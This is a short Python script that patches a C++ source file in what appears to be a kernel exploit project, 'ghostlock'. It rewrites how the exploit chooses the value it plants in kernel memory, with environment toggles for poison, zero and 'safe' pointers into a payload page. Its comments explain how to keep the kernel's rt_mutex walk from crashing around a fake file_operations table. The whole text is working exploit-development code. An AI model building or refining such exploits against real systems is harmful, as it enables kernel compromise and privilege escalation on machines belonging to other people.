p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
s = open(p, encoding='utf-8', newline='').read()
nl = "\r\n" if "\r\n" in s else "\n"

start = s.find("            const uint64_t clean_value =")
assert start > 0, "clean_value not found"
end = s.find(";", s.find("fake_fops", start))
end = s.find("\n", end)
block = s[start:end]

new = nl.join([
    "            /* R is both the value planted at T and the node the follow-up",
    "             * rt_mutex_enqueue() walks, so R+0x08/R+0x10/R+0x48 must be zero.",
    "             * fake_fops points at the file_operations table, whose first",
    "             * entries are non-zero, so GLK_CLEAN_SAFE_R plants a pointer to an",
    "             * untouched (all-zero) tail area of the same payload page instead:",
    "             * the kernel then owns a pointer into our page and the walk stops",
    "             * immediately. */",
    "            const uint64_t clean_value =",
    "                    std::getenv(\"GLK_CLEAN_POISON\") != nullptr",
    "                        ? 0xdead000000001000ULL",
    "                    : std::getenv(\"GLK_CLEAN_SAFE_R\") != nullptr",
    "                        ? static_cast<uint64_t>(",
    "                                  session::g_exploit_session.heap.current.base) + 0xF00ULL",
    "                    : std::getenv(\"GLK_CLEAN_ZEROVAL\") != nullptr",
    "                        ? clean_alias(0x03d2e908ULL)",
    "                        : static_cast<uint64_t>(",
    "                                  session::g_exploit_session.heap.current.fake_fops);",
])
s = s[:start] + new + s[end:]
open(p, 'w', encoding='utf-8', newline='').write(s)
print("GLK_CLEAN_SAFE_R added")
